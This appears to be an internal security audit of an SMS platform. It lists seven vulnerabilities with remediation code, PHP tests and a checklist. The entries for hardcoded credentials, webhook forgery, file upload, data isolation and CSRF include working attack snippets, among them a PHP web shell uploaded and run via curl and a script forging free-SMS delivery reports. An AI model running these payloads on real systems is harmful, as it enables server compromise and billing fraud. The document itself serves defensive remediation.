# Security Test Cases - Nexus SMS Platform
**Version:** 2.3
**Date:** January 8, 2026
**Classification:** CONFIDENTIAL

---

## CRITICAL SECURITY VULNERABILITIES TO FIX

### VULN-001: Hardcoded Credentials in Repository
**Severity:** P0 - CRITICAL
**CVSS Score:** 9.8 (Critical)
**Discovery Date:** January 8, 2026

**Affected Files:**
- `.env` (lines 23, 26, 41-43, 50-51, 82-83, 90)
- `CLAUDE.md` (lines 101-103)

**Vulnerability:**
Production credentials committed to version control:
- Database password
- Infobip API keys
- Admin credentials
- Email API keys
- CloudConvert JWT tokens

**Exploit Scenario:**
```bash
# Anyone with repository access can:
git clone repo
cat .env | grep PASSWORD
# Instant access to production database and SMS gateway
```

**Impact:**
- Complete system compromise
- Unauthorized SMS sending ($$ fraud)
- Customer data theft
- Database manipulation

**Remediation (URGENT):**
1. **Immediate (Today):**
   ```bash
   # Rotate ALL credentials
   - New database password
   - New Infobip API key
   - New admin password
   - New email API key
   - New CloudConvert token
   ```

2. **Remove from repository:**
   ```bash
   git rm .env --cached
   git filter-branch --force --index-filter \
     "git rm --cached --ignore-unmatch .env" \
     --prune-empty --tag-name-filter cat -- --all
   ```

3. **Add to .gitignore:**
   ```
   .env
   .env.*
   !.env.example
   ```

4. **Use secrets management:**
   - AWS Secrets Manager
   - HashiCorp Vault
   - Or encrypted environment variables

**Verification:**
```bash
# Ensure credentials not in history
git log --all --full-history -- .env
# Should return empty
```

**Status:** ⚠️ OPEN - Requires immediate action

---

### VULN-002: Webhook Signature Validation Bypass
**Severity:** P0 - CRITICAL
**CVSS Score:** 8.6 (High)
**File:** `app/Http/Controllers/WebhookController.php:327-410`

**Vulnerability:**
Webhook authentication can be bypassed with:
```bash
curl -X POST https://text.blueroots.io/api/webhooks/infobip/sms/delivery \
  -H "User-Agent: java/socket" \
  -d '{"status": "DELIVERED", "messageId": "xxx"}'
```

**Issues:**
1. No HMAC signature verification
2. User-Agent validation only (easily spoofed)
3. Non-production bypass allows curl
4. IP whitelisting disabled

**Impact:**
- Forge delivery reports (mark failed messages as delivered)
- Inject fake inbound messages
- Manipulate billing (fake cost reports)
- Bypass rate limiting

**Exploit:**
```python
import requests

# Forge delivery report
payload = {
    "results": [{
        "messageId": "target-message-id",
        "status": {"groupName": "DELIVERED"},
        "price": {"pricePerMessage": 0.0}  # Free SMS!
    }]
}

requests.post(
    "https://text.blueroots.io/api/webhooks/infobip/sms/delivery",
    json=payload,
    headers={"User-Agent": "java/socket"}
)
# Message marked delivered, no charges!
```

**Remediation:**
```php
// In WebhookController.php
private function validateWebhookSignature(Request $request): bool
{
    $webhookSecret = config('services.infobip.webhook_secret');
    $signature = $request->header('X-Infobip-Signature');

    if (!$signature) {
        Log::warning('Webhook signature missing', ['ip' => $request->ip()]);
        return false;
    }

    // Compute expected signature
    $payload = $request->getContent();
    $expectedSignature = hash_hmac('sha256', $payload, $webhookSecret);

    // Constant-time comparison to prevent timing attacks
    if (!hash_equals($expectedSignature, $signature)) {
        Log::warning('Webhook signature mismatch', [
            'ip' => $request->ip(),
            'user_agent' => $request->userAgent()
        ]);
        return false;
    }

    // Optional: Verify timestamp to prevent replay attacks
    $timestamp = $request->header('X-Infobip-Timestamp');
    if ($timestamp && abs(time() - $timestamp) > 300) {  // 5 min window
        Log::warning('Webhook timestamp expired');
        return false;
    }

    return true;
}
```

**Test Case:**
```php
// tests/Feature/Security/WebhookSecurityTest.php
public function test_webhook_rejects_invalid_signature()
{
    $response = $this->postJson('/api/webhooks/infobip/sms/delivery', [
        'results' => [['messageId' => 'test', 'status' => ['groupName' => 'DELIVERED']]]
    ], [
        'User-Agent' => 'java/socket',
        'X-Infobip-Signature' => 'invalid-signature'
    ]);

    $response->assertStatus(401);
}

public function test_webhook_accepts_valid_signature()
{
    $payload = json_encode(['results' => [...]]);
    $signature = hash_hmac('sha256', $payload, config('services.infobip.webhook_secret'));

    $response = $this->postJson('/api/webhooks/infobip/sms/delivery',
        json_decode($payload, true),
        ['X-Infobip-Signature' => $signature]
    );

    $response->assertStatus(200);
}
```

**Status:** ⚠️ OPEN - Critical fix required

---

### VULN-003: File Upload - Remote Code Execution
**Severity:** P0 - CRITICAL
**CVSS Score:** 9.8 (Critical)
**File:** `app/Http/Controllers/Api/ComposeController.php:72-78`

**Vulnerability:**
MMS file uploads accept ANY file type without validation.

**Exploit:**
```bash
# Upload PHP web shell
echo '<?php system($_GET["cmd"]); ?>' > shell.php
curl -X POST https://text.blueroots.io/api/compose \
  -F "api_key=VALID_API_KEY" \
  -F "mms_files[]=@shell.php" \
  -F "to=5551234567" \
  -F "message=test"

# Execute commands
curl https://text.blueroots.io/uploads/1641234567.php?cmd=ls
# RCE achieved!
```

**Current Code:**
```php
if ($request->mms_files) {
    foreach ($request->mms_files as $key => $file) {
        $messageFiles[] = $fileName = time() . $key . '.' . $file->extension();
        $file->move(public_path('uploads/'), $fileName);  // ⚠️ NO VALIDATION!
    }
}
```

**Impact:**
- Remote Code Execution (RCE)
- Full server compromise
- Customer data theft
- Pivot to other systems

**Remediation:**
```php
// In Api/ComposeController.php
if ($request->hasFile('mms_files')) {
    $validator = Validator::make($request->all(), [
        'mms_files.*' => [
            'required',
            'file',
            'mimes:jpeg,jpg,png,gif,mp4,mov,avi,mp3,wav',  // Whitelist
            'max:5120'  // 5MB max
        ]
    ]);

    if ($validator->fails()) {
        return response()->json(['error' => 'Invalid file type'], 400);
    }

    foreach ($request->file('mms_files') as $file) {
        // Validate MIME type (not just extension)
        $mimeType = $file->getMimeType();
        $allowedMimes = ['image/jpeg', 'image/png', 'image/gif', 'video/mp4'];

        if (!in_array($mimeType, $allowedMimes)) {
            return response()->json(['error' => 'Invalid file type'], 400);
        }

        // Generate random filename to prevent enumeration
        $fileName = Str::uuid() . '.' . $file->getClientOriginalExtension();

        // Store in non-public directory or CDN
        $path = $file->storeAs('mms-files', $fileName, 'linode');  // Use Linode CDN

        $messageFiles[] = Storage::disk('linode')->url($path);
    }
}
```

**Additional Security:**
```apache
# .htaccess in public/uploads/
<FilesMatch "\.(php|php3|php4|php5|phtml|pl|py|jsp|asp|htm|html|shtml|sh|cgi)$">
    Require all denied
</FilesMatch>
```

**Test Case:**
```php
public function test_rejects_php_file_upload()
{
    Storage::fake('public');

    $phpFile = UploadedFile::fake()->create('malware.php', 10);

    $response = $this->postJson('/api/compose', [
        'api_key' => $this->validApiKey,
        'to' => '5551234567',
        'message' => 'test',
        'mms_files' => [$phpFile]
    ]);

    $response->assertStatus(400);
    $response->assertJson(['error' => 'Invalid file type']);
}
```

**Status:** ⚠️ OPEN - Requires immediate fix

---

### VULN-004: Customer Data Isolation Bypass
**Severity:** P0 - CRITICAL
**CVSS Score:** 8.1 (High)
**File:** `app/Http/Controllers/Customer/CampaignController.php:164`

**Vulnerability:**
Customer A can view Customer B's campaigns by manipulating campaign IDs.

**Exploit:**
```http
GET /customer/campaigns/999/overview HTTP/1.1
Cookie: customer_session=CUSTOMER_A_SESSION
# Returns Customer B's campaign data if campaign_id=999 belongs to Customer B
```

**Vulnerable Code:**
```php
public function overview($id)
{
    $campaign = Campaign::where('id', $id)->firstOrFail();
    // Missing: ->where('customer_id', auth('customer')->user()->id)
    return view('customer.campaigns.overview', compact('campaign'));
}
```

**Impact:**
- Competitor intelligence (view other customers' campaigns)
- Contact list theft
- Message content exposure
- Business strategy disclosure

**Affected Endpoints:**
- `/customer/campaigns/{id}/overview` (line 164)
- Potentially others - needs full audit

**Remediation:**
```php
// Create Policy class
// app/Policies/CampaignPolicy.php
class CampaignPolicy
{
    public function view(Customer $customer, Campaign $campaign): bool
    {
        return $campaign->customer_id === $customer->id
            || $customer->type === 'staff' && $customer->owner_id === $campaign->customer_id;
    }
}

// In CampaignController.php
public function overview($id)
{
    $campaign = Campaign::findOrFail($id);
    $this->authorize('view', $campaign);  // Laravel Policy

    return view('customer.campaigns.overview', compact('campaign'));
}

// Or use route model binding with scope
// routes/web.php
Route::get('/campaigns/{campaign:id}', [CampaignController::class, 'overview'])
    ->middleware(['auth:customer'])
    ->scopeBindings();  // Automatically scopes by customer_id

// In Campaign model
public function resolveRouteBinding($value, $field = null)
{
    return $this->where($field ?? 'id', $value)
                ->where('customer_id', auth('customer')->id())
                ->firstOrFail();
}
```

**Test Case:**
```php
public function test_customer_cannot_view_other_customer_campaigns()
{
    $customerA = Customer::factory()->create();
    $customerB = Customer::factory()->create();

    $campaignB = Campaign::factory()->create(['customer_id' => $customerB->id]);

    $this->actingAs($customerA, 'customer')
         ->get("/customer/campaigns/{$campaignB->id}/overview")
         ->assertStatus(403);  // Forbidden
}
```

**Status:** ⚠️ OPEN - Requires immediate fix

---

## MEDIUM SEVERITY VULNERABILITIES

### VULN-005: CSRF Protection Disabled on Critical Endpoints
**Severity:** P1 - HIGH
**File:** `app/Http/Middleware/VerifyCsrfToken.php:14-28`

**Issue:**
```php
protected $except = [
    '/import/template',  // ⚠️ Should require CSRF
    // ...webhooks are OK to exclude
];
```

**Impact:**
- Cross-Site Request Forgery on template imports
- Attacker can trick admin into importing malicious templates

**Exploit:**
```html
<!-- Attacker's website -->
<form action="https://text.blueroots.io/import/template" method="POST" id="csrf">
    <input name="template_file" value="malicious_template.zip">
</form>
<script>document.getElementById('csrf').submit();</script>
<!-- Admin visits attacker site while logged in → malicious import executes -->
```

**Remediation:**
- Remove `/import/template` from $except
- Ensure all forms include @csrf token
- Or convert to API endpoint with token auth

---

### VULN-006: API Authentication Timing Attack
**Severity:** P1 - HIGH
**Files:** Multiple API controllers

**Vulnerable Code:**
```php
$authorizationToken = AuthorizationToken::where('access_token', $request->api_key)->first();
if(!$authorizationToken){
    return response()->json(['response'=>'1003']);
}
```

**Issue:**
- String comparison not constant-time
- Attacker can enumerate valid tokens by measuring response times

**Remediation:**
```php
$token = $request->header('Authorization') ?? $request->input('api_key');

$authorizationToken = AuthorizationToken::where('access_token', hash('sha256', $token))->first();

if (!$authorizationToken || !hash_equals($authorizationToken->access_token, hash('sha256', $token))) {
    // Add rate limiting
    RateLimiter::hit('api-auth-failed:' . $request->ip(), 60);
    sleep(1);  // Constant time delay
    return response()->json(['error' => 'Unauthorized'], 401);
}
```

---

### VULN-007: Queue Monitor Password in Plaintext
**Severity:** P2 - MEDIUM
**File:** `app/Http/Controllers/QueueMonitorController.php:21`

**Issue:**
```php
if ($password === $correctPassword) {  // Plaintext comparison
```

**Remediation:**
```php
// Use Laravel auth or hash passwords
$correctPasswordHash = config('queue.monitor_password_hash');
if (!Hash::check($password, $correctPasswordHash)) {
    return response('Unauthorized', 401);
}
```

---

## SECURITY TEST CHECKLIST

### Authentication Tests
- [ ] Test admin login with invalid password
- [ ] Verify session regeneration after login
- [ ] Test account lockout after 5 failed attempts
- [ ] Verify password reset flow
- [ ] Test remember me functionality
- [ ] Check session timeout (30 min inactivity)

### Authorization Tests
- [ ] Customer A cannot access Customer B's data
- [ ] Staff customer can only access owner's data
- [ ] Admin has full access
- [ ] API tokens scoped to correct customer
- [ ] Guest users redirected to login

### Input Validation Tests
- [ ] SQL injection attempts blocked
- [ ] XSS payloads escaped
- [ ] File upload validation (type, size, content)
- [ ] Phone number validation
- [ ] Email validation
- [ ] CSV parsing safety

### Integration Security Tests
- [ ] Webhook signature validation
- [ ] Infobip API key not exposed in responses
- [ ] CDN file permissions (public read, no write)
- [ ] Database connection string not leaked

### Configuration Security Tests
- [ ] .env file not in version control
- [ ] Debug mode OFF in production
- [ ] APP_KEY set and random
- [ ] Database credentials rotated
- [ ] HTTPS enforced
- [ ] Security headers present (HSTS, X-Frame-Options, CSP)

---

## SECURITY SCAN RESULTS

### Static Analysis (PHPStan)
```bash
./vendor/bin/phpstan analyse app --level=8

# Expected issues to fix:
- Undefined property accesses
- Missing type hints
- Potential null pointer exceptions
```

### Dependency Vulnerabilities (Composer Audit)
```bash
composer audit

# Check for:
- Outdated Laravel version
- Known CVEs in dependencies
```

### OWASP Top 10 Coverage

| OWASP Risk | Status | Notes |
|------------|--------|-------|
| A01:2021 - Broken Access Control | 🔴 FAIL | VULN-004 |
| A02:2021 - Cryptographic Failures | 🔴 FAIL | VULN-001 |
| A03:2021 - Injection | ✅ PASS | Laravel ORM protects |
| A04:2021 - Insecure Design | ⚠️ PARTIAL | Webhook validation |
| A05:2021 - Security Misconfiguration | 🔴 FAIL | Debug mode, .env |
| A06:2021 - Vulnerable Components | ⚠️ PARTIAL | Needs audit |
| A07:2021 - Auth Failures | ⚠️ PARTIAL | No MFA |
| A08:2021 - Software/Data Integrity | 🔴 FAIL | VULN-002 |
| A09:2021 - Logging Failures | ⚠️ PARTIAL | Incomplete logging |
| A10:2021 - SSRF | ✅ PASS | N/A |

---

## REMEDIATION PLAN

### Phase 1: Critical (Week 1)
1. Rotate all credentials (VULN-001)
2. Remove .env from repository
3. Fix webhook validation (VULN-002)
4. Fix file upload validation (VULN-003)
5. Fix customer data isolation (VULN-004)

### Phase 2: High (Week 2)
6. Add Laravel Policies for authorization
7. Fix CSRF protection (VULN-005)
8. Implement rate limiting on auth endpoints
9. Add security headers

### Phase 3: Medium (Week 3-4)
10. Hash queue monitor password
11. Add MFA for admin accounts
12. Implement audit logging
13. Set up security monitoring

---

**Classification:** CONFIDENTIAL
**Distribution:** Security team, Tech leads only
**Last Updated:** January 8, 2026
